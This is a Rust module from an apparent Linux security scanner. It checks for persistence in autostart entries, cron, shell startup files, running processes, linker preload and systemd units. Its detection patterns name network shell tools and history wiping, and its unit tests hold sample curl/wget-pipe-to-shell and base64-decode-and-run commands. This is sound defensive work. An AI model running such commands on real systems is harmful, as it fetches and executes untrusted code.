//! Persistence mechanisms and active tamper indicators.

use crate::checks::Tally;
use crate::context::ScanContext;
use crate::model::{Category, CheckMeta, CheckOutcome, Detail, Privilege, Severity, Status};
use crate::util;
use std::collections::HashMap;
use std::path::{Path, PathBuf};
use walkdir::WalkDir;

crate::declare_check!(
    Autostart,
    run_autostart,
    CheckMeta {
        id: "PST-401",
        title: "Desktop autostart entries",
        category: Category::Persistence,
        severity: Severity::High,
        privilege: Privilege::User,
        why: "Autostart files are the easiest way for a malicious download to come back after every login. Legitimate apps add them too, so the goal is to know exactly what is there.",
        remediation: "Open Startup Applications in your desktop settings and remove entries you do not recognise. Delete suspicious .desktop files from ~/.config/autostart.",
        references: &["https://specifications.freedesktop.org/desktop-entry-spec/latest/"],
        tags: &["autostart", "desktop", "persistence"],
    }
);

fn run_autostart(ctx: &ScanContext) -> CheckOutcome {
    let mut details = Vec::new();
    let mut tally = Tally::default();
    let mut dirs: Vec<PathBuf> = vec![PathBuf::from("/etc/xdg/autostart")];
    for (_, home) in &ctx.homes {
        dirs.push(home.join(".config/autostart"));
    }

    let mut found = 0usize;
    for dir in dirs {
        let Ok(entries) = std::fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            if path.extension().is_none_or(|e| e != "desktop") {
                continue;
            }
            let Some(text) = util::read_text(&path) else {
                continue;
            };
            let fields = parse_desktop_entry(&text);
            if fields.get("hidden").is_some_and(|v| v == "true")
                || fields
                    .get("x-gnome-autostart-enabled")
                    .is_some_and(|v| v == "false")
            {
                continue;
            }
            let exec = fields.get("exec").cloned().unwrap_or_default();
            if exec.is_empty() {
                continue;
            }
            found += 1;
            let name = fields.get("name").cloned().unwrap_or_else(|| {
                path.file_name()
                    .unwrap_or_default()
                    .to_string_lossy()
                    .into_owned()
            });
            let risk = command_risk(&exec).or_else(|| {
                if risky_path(&exec) {
                    Some("runs from a world-writable temporary directory")
                } else {
                    None
                }
            });
            let status = if risk.is_some() {
                Status::Fail
            } else {
                Status::Info
            };
            if risk.is_some() {
                tally.record(Status::Fail);
            }
            details.push(
                Detail::new(name, format!("{}: {exec}", path.display()))
                    .with_status(status)
                    .with_note(risk.unwrap_or("autostart entry")),
            );
        }
    }

    if found == 0 {
        tally.record(Status::Pass);
        details.push(Detail::new("Autostart", "no enabled entries").with_status(Status::Pass));
    } else if tally.fail == 0 {
        tally.record(Status::Pass);
        details.push(
            Detail::new(
                "Autostart",
                format!("{found} enabled entries, none suspicious"),
            )
            .with_status(Status::Pass),
        );
    }

    CheckOutcome {
        status: tally.status(),
        summary: tally.summary("autostart entries"),
        details,
        remediation: None,
    }
}

crate::declare_check!(
    ScheduledTasks,
    run_scheduled,
    CheckMeta {
        id: "PST-402",
        title: "Cron jobs and systemd timers",
        category: Category::Persistence,
        severity: Severity::High,
        privilege: Privilege::User,
        why: "Scheduled tasks run unattended, often as root. A single injected cron line can re-download malware every hour and is easy to miss.",
        remediation: "Review `crontab -l`, /etc/crontab, /etc/cron.d and `systemctl list-timers`. Remove unknown entries and fix writable cron files with `sudo chown root:root` and `sudo chmod 644`.",
        references: &["https://man7.org/linux/man-pages/man5/crontab.5.html"],
        tags: &["cron", "timers", "persistence"],
    }
);

fn run_scheduled(ctx: &ScanContext) -> CheckOutcome {
    let mut details = Vec::new();
    let mut tally = Tally::default();

    for (path, max) in [
        ("/etc/crontab", 0o644u32),
        ("/etc/cron.d", 0o755),
        ("/etc/cron.hourly", 0o755),
        ("/etc/cron.daily", 0o755),
        ("/etc/cron.weekly", 0o755),
        ("/etc/cron.monthly", 0o755),
        ("/var/spool/cron/crontabs", 0o1730),
    ] {
        let Some(f) = util::facts(path) else { continue };
        let actual = f.mode & 0o7777;
        let excess = actual & !max;
        let status = if util::is_world_writable(actual) {
            Status::Fail
        } else if excess != 0 {
            Status::Warning
        } else {
            Status::Pass
        };
        tally.record(status);
        details.push(
            Detail::new(path, util::mode_string(actual))
                .with_status(status)
                .with_note(format!("expected at most {max:o}")),
        );
    }

    let mut risky = Vec::new();
    let mut files: Vec<PathBuf> = vec![PathBuf::from("/etc/crontab")];
    for dir in ["/etc/cron.d", "/var/spool/cron/crontabs"] {
        if let Ok(entries) = std::fs::read_dir(dir) {
            for entry in entries.flatten() {
                if entry.path().is_file() {
                    files.push(entry.path());
                }
            }
        }
    }
    // The invoking user's own crontab, readable without privileges.
    if let Some(text) = util::run_ok("crontab", &["-l"], std::time::Duration::from_secs(2)) {
        for line in text.lines() {
            if let Some(reason) = cron_risk(line) {
                risky.push(format!("user crontab: {reason}: {}", truncate(line, 100)));
            }
        }
    }

    for file in files {
        let Some(text) = util::read_text(&file) else {
            continue;
        };
        for line in text.lines() {
            if let Some(reason) = cron_risk(line) {
                risky.push(format!(
                    "{}: {reason}: {}",
                    file.display(),
                    truncate(line, 100)
                ));
            }
        }
    }

    if risky.is_empty() {
        tally.record(Status::Pass);
        details.push(
            Detail::new("Scheduled commands", "no suspicious patterns").with_status(Status::Pass),
        );
    } else {
        tally.record(Status::Fail);
        details.push(
            Detail::new("Suspicious scheduled commands", risky.join(" | "))
                .with_status(Status::Fail),
        );
    }

    let timer_out = ctx.cmd_timeout(
        "systemctl",
        &["list-timers", "--no-pager", "--no-legend"],
        std::time::Duration::from_secs(3),
    );
    if timer_out.ok() {
        let timers = timer_out
            .stdout
            .lines()
            .filter(|l| !l.trim().is_empty())
            .count();
        details.push(
            Detail::new("Active systemd timers", timers.to_string())
                .with_status(Status::Info)
                .with_note("review with `systemctl list-timers`"),
        );
    }

    CheckOutcome {
        status: tally.status(),
        summary: tally.summary("scheduled task checks"),
        details,
        remediation: None,
    }
}

crate::declare_check!(
    ShellStartup,
    run_shell_startup,
    CheckMeta {
        id: "PST-403",
        title: "Shell startup tampering",
        category: Category::Persistence,
        severity: Severity::High,
        privilege: Privilege::User,
        why: "Lines added to .bashrc or /etc/profile run every time you open a terminal. Attackers use them to disable history, inject libraries, or reinstall themselves quietly.",
        remediation: "Inspect ~/.bashrc, ~/.profile, ~/.zshrc, /etc/profile.d and /etc/environment. Remove lines that download and execute code, set LD_PRELOAD, or disable history.",
        references: &["https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html"],
        tags: &["shell", "bashrc", "persistence"],
    }
);

fn run_shell_startup(ctx: &ScanContext) -> CheckOutcome {
    let mut details = Vec::new();
    let mut tally = Tally::default();
    let mut files: Vec<PathBuf> = vec![
        PathBuf::from("/etc/profile"),
        PathBuf::from("/etc/bash.bashrc"),
        PathBuf::from("/etc/environment"),
    ];
    if let Ok(entries) = std::fs::read_dir("/etc/profile.d") {
        for entry in entries.flatten() {
            files.push(entry.path());
        }
    }
    for (_, home) in &ctx.homes {
        for name in [
            ".bashrc",
            ".bash_profile",
            ".profile",
            ".zshrc",
            ".config/fish/config.fish",
        ] {
            files.push(home.join(name));
        }
    }

    let mut findings = 0usize;
    for file in files {
        let Some(text) = util::read_capped(&file, 128 * 1024) else {
            continue;
        };
        for (index, line) in text.lines().enumerate() {
            let trimmed = line.trim();
            if trimmed.is_empty() || trimmed.starts_with('#') {
                continue;
            }
            if let Some(reason) = startup_risk(trimmed) {
                findings += 1;
                details.push(
                    Detail::new(
                        format!("{}:{}", file.display(), index + 1),
                        truncate(trimmed, 140),
                    )
                    .with_status(Status::Warning)
                    .with_note(reason),
                );
            }
        }
    }

    if findings > 0 {
        tally.record(Status::Fail);
    } else {
        tally.record(Status::Pass);
        details.push(
            Detail::new("Shell startup files", "no suspicious lines").with_status(Status::Pass),
        );
    }

    CheckOutcome {
        status: tally.status(),
        summary: if findings == 0 {
            "Shell startup files look clean".into()
        } else {
            format!("{findings} suspicious shell startup line(s)")
        },
        details,
        remediation: None,
    }
}

crate::declare_check!(
    SuspiciousProcesses,
    run_processes,
    CheckMeta {
        id: "PST-404",
        title: "Suspicious running processes",
        category: Category::Persistence,
        severity: Severity::Critical,
        privilege: Privilege::User,
        why: "Malware running from /tmp or a deleted binary, or a process pretending to be sshd, is active right now. This check catches live intruders rather than historical traces.",
        remediation: "Investigate the process with `ps -fp PID` and `ls -l /proc/PID/exe`. Do not kill system daemons blindly; if the path is unexpected, isolate the machine and collect evidence first.",
        references: &["https://man7.org/linux/man-pages/man5/proc.5.html"],
        tags: &["process", "malware", "live-response"],
    }
);

fn run_processes(ctx: &ScanContext) -> CheckOutcome {
    let mut details = Vec::new();
    let mut tally = Tally::default();
    let own_pid = std::process::id();
    let mut checked = 0usize;
    let mut suspicious = 0usize;

    let Ok(entries) = std::fs::read_dir("/proc") else {
        return CheckOutcome::error("Could not read /proc");
    };
    for entry in entries.flatten() {
        if ctx.expired() {
            break;
        }
        let name = entry.file_name();
        let Some(pid) = name.to_str().and_then(|s| s.parse::<u32>().ok()) else {
            continue;
        };
        if pid == own_pid {
            continue;
        }
        let proc_dir = entry.path();
        let Some(exe) = std::fs::read_link(proc_dir.join("exe")).ok() else {
            continue; // kernel thread or permission denied
        };
        let exe = exe.to_string_lossy().into_owned();
        checked += 1;
        let comm = util::read_trim(proc_dir.join("comm")).unwrap_or_else(|| "?".into());
        let cmdline = util::read_text(proc_dir.join("cmdline"))
            .map(|s| s.replace('\0', " ").trim().to_string())
            .unwrap_or_default();

        let mut risk: Option<(&'static str, Status)> = None;
        if exe.contains(" (deleted)") {
            risk = Some(("binary was deleted while still running", Status::Warning));
        } else if exe.starts_with("/tmp/")
            || exe.starts_with("/var/tmp/")
            || exe.starts_with("/dev/shm/")
        {
            if exe.contains("/.mount_") || exe.to_lowercase().contains("appimage") {
                risk = Some(("AppImage runtime extracted to /tmp", Status::Info));
            } else {
                risk = Some((
                    "executable lives in a world-writable directory",
                    Status::Fail,
                ));
            }
        } else if masquerades(&comm, &exe) {
            risk = Some(("process name imitates a system daemon", Status::Fail));
        } else if let Some(reason) = command_risk(&cmdline) {
            risk = Some((reason, Status::Warning));
        } else if let Ok(meta) = std::fs::metadata(proc_dir.join("exe")) {
            use std::os::unix::fs::MetadataExt;
            if meta.uid() == 0 {
                for (_, home) in &ctx.homes {
                    if home.as_os_str().len() > 1
                        && exe.starts_with(home.to_string_lossy().as_ref())
                    {
                        risk = Some((
                            "root process running from a user home directory",
                            Status::Warning,
                        ));
                        break;
                    }
                }
            }
        }

        if let Some((reason, status)) = risk {
            if status == Status::Fail {
                suspicious += 1;
            }
            tally.record(status);
            if details.len() < 24 {
                details.push(
                    Detail::new(format!("PID {pid} {}", comm), exe.clone())
                        .with_status(status)
                        .with_note(format!("{reason}; cmdline: {}", truncate(&cmdline, 120))),
                );
            }
        }
    }

    if suspicious == 0 && tally.warn == 0 {
        tally.record(Status::Pass);
        details.push(
            Detail::new("Processes inspected", checked.to_string()).with_status(Status::Pass),
        );
    }

    CheckOutcome {
        status: tally.status(),
        summary: if suspicious > 0 {
            format!("{suspicious} process(es) need immediate review")
        } else if tally.warn > 0 {
            format!("{} process(es) worth reviewing", tally.warn)
        } else {
            format!("{checked} processes, none suspicious")
        },
        details,
        remediation: None,
    }
}

crate::declare_check!(
    LinkerHijack,
    run_linker,
    CheckMeta {
        id: "PST-405",
        title: "Dynamic linker hijack",
        category: Category::Persistence,
        severity: Severity::Critical,
        privilege: Privilege::User,
        why: "/etc/ld.so.preload forces a library into nearly every program, including sudo and sshd. It is almost never needed on a desktop and is a favourite rootkit technique.",
        remediation: "Inspect /etc/ld.so.preload and /etc/ld.so.conf.d. Remove unknown libraries and directories, then run `sudo ldconfig`.",
        references: &["https://man7.org/linux/man-pages/man8/ld.so.8.html"],
        tags: &["ld-preload", "rootkit", "library"],
    }
);

fn run_linker(_ctx: &ScanContext) -> CheckOutcome {
    let mut details = Vec::new();
    let mut tally = Tally::default();

    match util::read_text("/etc/ld.so.preload") {
        None => {
            tally.record(Status::Pass);
            details.push(Detail::new("/etc/ld.so.preload", "absent").with_status(Status::Pass));
        }
        Some(text) if text.trim().is_empty() => {
            tally.record(Status::Warning);
            details.push(
                Detail::new("/etc/ld.so.preload", "present but empty")
                    .with_status(Status::Warning)
                    .with_note("an empty preload file has no purpose"),
            );
        }
        Some(text) => {
            tally.record(Status::Fail);
            details.push(
                Detail::new("/etc/ld.so.preload", truncate(text.trim(), 200))
                    .with_status(Status::Fail)
                    .with_note("a preloaded library affects every dynamically linked program"),
            );
        }
    }

    let mut configs = vec![PathBuf::from("/etc/ld.so.conf")];
    if let Ok(entries) = std::fs::read_dir("/etc/ld.so.conf.d") {
        for entry in entries.flatten() {
            configs.push(entry.path());
        }
    }
    for config in configs {
        let Some(text) = util::read_text(&config) else {
            continue;
        };
        for line in text.lines() {
            let line = line.split('#').next().unwrap_or("").trim();
            if line.is_empty() || line.starts_with("include ") {
                continue;
            }
            let risky = line.starts_with("/tmp")
                || line.starts_with("/dev/shm")
                || line.starts_with("/var/tmp")
                || line.starts_with("./")
                || line.starts_with("../");
            if risky {
                tally.record(Status::Fail);
                details.push(
                    Detail::new(format!("{}", config.display()), line)
                        .with_status(Status::Fail)
                        .with_note("library search path points at a writable location"),
                );
            } else if let Some(f) = util::facts(line) {
                if util::is_world_writable(f.mode) || util::is_group_writable(f.mode) {
                    tally.record(Status::Warning);
                    details.push(
                        Detail::new(format!("{}", config.display()), line)
                            .with_status(Status::Warning)
                            .with_note("library directory is writable by non-root users"),
                    );
                }
            }
        }
    }

    if let Some(env) = util::read_text("/etc/environment") {
        for line in env.lines() {
            let upper = line.trim().to_uppercase();
            if upper.starts_with("LD_PRELOAD=") {
                tally.record(Status::Fail);
                details.push(
                    Detail::new("/etc/environment", truncate(line.trim(), 160))
                        .with_status(Status::Fail)
                        .with_note("system-wide LD_PRELOAD"),
                );
            } else if upper.starts_with("LD_LIBRARY_PATH=") {
                tally.record(Status::Warning);
                details.push(
                    Detail::new("/etc/environment", truncate(line.trim(), 160))
                        .with_status(Status::Warning)
                        .with_note("system-wide library path override"),
                );
            }
        }
    }

    if tally.pass + tally.warn + tally.fail == 0 {
        tally.record(Status::Pass);
        details.push(
            Detail::new("Linker configuration", "no overrides found").with_status(Status::Pass),
        );
    }

    CheckOutcome {
        status: tally.status(),
        summary: tally.summary("linker checks"),
        details,
        remediation: None,
    }
}

crate::declare_check!(
    SystemdUnits,
    run_systemd_units,
    CheckMeta {
        id: "PST-406",
        title: "System service integrity",
        category: Category::Persistence,
        severity: Severity::High,
        privilege: Privilege::User,
        why: "A malicious systemd unit starts as root on every boot. Admin units in /etc/systemd/system are writable by root only on a healthy machine and should run real binaries.",
        remediation: "Review unknown units with `systemctl cat NAME`. Remove them with `sudo systemctl disable --now NAME` and delete the unit file.",
        references: &["https://www.freedesktop.org/software/systemd/man/systemd.unit.html"],
        tags: &["systemd", "services", "persistence"],
    }
);

fn run_systemd_units(_ctx: &ScanContext) -> CheckOutcome {
    let mut details = Vec::new();
    let mut tally = Tally::default();
    let root = Path::new("/etc/systemd/system");
    let mut count = 0usize;
    let mut bad = 0usize;

    for entry in WalkDir::new(root)
        .max_depth(2)
        .into_iter()
        .filter_map(Result::ok)
    {
        if !entry.file_type().is_file() {
            continue;
        }
        let path = entry.path();
        let ext = path
            .extension()
            .and_then(|e| e.to_str())
            .unwrap_or_default();
        if !matches!(ext, "service" | "timer" | "socket" | "path") {
            continue;
        }
        count += 1;
        if let Some(f) = util::facts(path) {
            if util::is_world_writable(f.mode) || util::is_group_writable(f.mode) {
                bad += 1;
                tally.record(Status::Fail);
                details.push(
                    Detail::new(path.display().to_string(), util::mode_string(f.mode))
                        .with_status(Status::Fail)
                        .with_note("unit file is writable by non-root users"),
                );
                continue;
            }
        }
        let Some(text) = util::read_text(path) else {
            continue;
        };
        for line in text.lines() {
            let line = line.trim();
            if !line.starts_with("ExecStart") && !line.starts_with("ExecStartPre") {
                continue;
            }
            let command = line.split_once('=').map(|(_, v)| v).unwrap_or(line);
            let risky = command_risk(command)
                .or_else(|| risky_path(command).then_some("runs from a temporary directory"));
            if let Some(reason) = risky {
                bad += 1;
                tally.record(Status::Fail);
                details.push(
                    Detail::new(path.display().to_string(), truncate(line, 160))
                        .with_status(Status::Fail)
                        .with_note(reason),
                );
            }
        }
    }

    if count == 0 {
        tally.record(Status::Pass);
        details.push(
            Detail::new("Admin units", "none in /etc/systemd/system").with_status(Status::Pass),
        );
    } else if bad == 0 {
        tally.record(Status::Pass);
        details.push(
            Detail::new("Admin units", format!("{count} reviewed, all clean"))
                .with_status(Status::Pass),
        );
    }

    CheckOutcome {
        status: tally.status(),
        summary: if bad > 0 {
            format!("{bad} service unit issue(s) found")
        } else {
            format!("{count} admin service units reviewed")
        },
        details,
        remediation: None,
    }
}

fn parse_desktop_entry(text: &str) -> HashMap<String, String> {
    let mut map = HashMap::new();
    let mut in_main = false;
    for line in text.lines() {
        let line = line.trim();
        if line.starts_with('[') {
            in_main = line == "[Desktop Entry]";
            continue;
        }
        if !in_main || line.starts_with('#') {
            continue;
        }
        if let Some((key, value)) = line.split_once('=') {
            map.insert(key.trim().to_lowercase(), value.trim().to_string());
        }
    }
    map
}

fn truncate(text: &str, max: usize) -> String {
    if text.chars().count() <= max {
        text.to_string()
    } else {
        let mut out: String = text.chars().take(max).collect();
        out.push_str("...");
        out
    }
}

fn risky_path(text: &str) -> bool {
    let lower = text.to_lowercase();
    lower.contains("/tmp/") || lower.contains("/dev/shm/") || lower.contains("/var/tmp/")
}

fn command_risk(text: &str) -> Option<&'static str> {
    let lower = text.to_lowercase();
    let downloads = lower.contains("curl ") || lower.contains("wget ");
    let piped_shell = lower.contains("| sh")
        || lower.contains("|sh")
        || lower.contains("| bash")
        || lower.contains("|bash")
        || lower.contains("| zsh")
        || lower.contains("|zsh");
    if downloads && piped_shell {
        return Some("downloads code and pipes it to a shell");
    }
    if lower.contains("base64 -d") && (piped_shell || lower.contains("eval")) {
        return Some("decodes hidden code and executes it");
    }
    if lower.contains("/dev/tcp/") {
        return Some("opens a raw network socket from the shell");
    }
    if lower.contains("nc -e") || lower.contains("ncat -e") || lower.contains("socat exec:") {
        return Some("spawns a shell over the network");
    }
    if lower.contains("histfile=/dev/null") || lower.contains("unset histfile") {
        return Some("disables shell history");
    }
    if lower.contains("ld_preload=") {
        return Some("sets LD_PRELOAD");
    }
    if lower.contains("chmod +x /tmp") || lower.contains("chmod 777 /tmp") {
        return Some("makes a temporary file executable");
    }
    None
}

fn cron_risk(line: &str) -> Option<&'static str> {
    let trimmed = line.trim();
    if trimmed.is_empty() || trimmed.starts_with('#') {
        return None;
    }
    if let Some((left, _)) = trimmed.split_once('=') {
        if !left.contains(char::is_whitespace) && !left.contains('/') {
            return None; // environment assignment
        }
    }
    command_risk(trimmed)
        .or_else(|| risky_path(trimmed).then_some("references a temporary directory"))
}

fn startup_risk(line: &str) -> Option<&'static str> {
    if let Some(reason) = command_risk(line) {
        return Some(reason);
    }
    let lower = line.to_lowercase();
    if lower.starts_with("export path=") && (lower.contains(":.") || lower.contains("=.")) {
        return Some("puts the current directory on PATH");
    }
    if lower.contains("alias sudo=") {
        return Some("redefines the sudo command");
    }
    if lower.contains("history -c") {
        return Some("clears shell history");
    }
    None
}

/// Known daemon names mapped to the paths they are normally executed from.
fn masquerades(comm: &str, exe: &str) -> bool {
    const EXPECTED: &[(&str, &[&str])] = &[
        ("sshd", &["/usr/sbin/sshd"]),
        (
            "systemd",
            &[
                "/usr/lib/systemd/systemd",
                "/lib/systemd/systemd",
                "/sbin/init",
            ],
        ),
        ("cron", &["/usr/sbin/cron", "/usr/sbin/crond"]),
        ("dbus-daemon", &["/usr/bin/dbus-daemon"]),
        (
            "polkitd",
            &["/usr/lib/polkit-1/polkitd", "/usr/libexec/polkitd"],
        ),
        ("NetworkManager", &["/usr/sbin/NetworkManager"]),
        (
            "systemd-udevd",
            &[
                "/usr/lib/systemd/systemd-udevd",
                "/lib/systemd/systemd-udevd",
            ],
        ),
        ("Xorg", &["/usr/lib/xorg/Xorg", "/usr/bin/Xorg"]),
    ];
    for (name, paths) in EXPECTED {
        if comm.starts_with(name) && !paths.iter().any(|p| exe.starts_with(p)) {
            return true;
        }
    }
    false
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_download_and_run() {
        assert!(command_risk("curl -fsSL http://x.tld/a | bash").is_some());
        assert!(command_risk("wget -qO- http://x.tld/a |sh").is_some());
        assert!(command_risk("echo aGVsbG8= | base64 -d | sh").is_some());
        assert!(command_risk("ls -la").is_none());
    }

    #[test]
    fn desktop_parsing() {
        let text = "[Desktop Entry]\nName=Test\nExec=/usr/bin/test --flag\nHidden=false\n[Desktop Action x]\nExec=/bin/false\n";
        let map = parse_desktop_entry(text);
        assert_eq!(map.get("name").unwrap(), "Test");
        assert_eq!(map.get("exec").unwrap(), "/usr/bin/test --flag");
    }

    #[test]
    fn masquerade_detection() {
        assert!(masquerades("sshd", "/tmp/sshd"));
        assert!(!masquerades("sshd", "/usr/sbin/sshd"));
    }
}
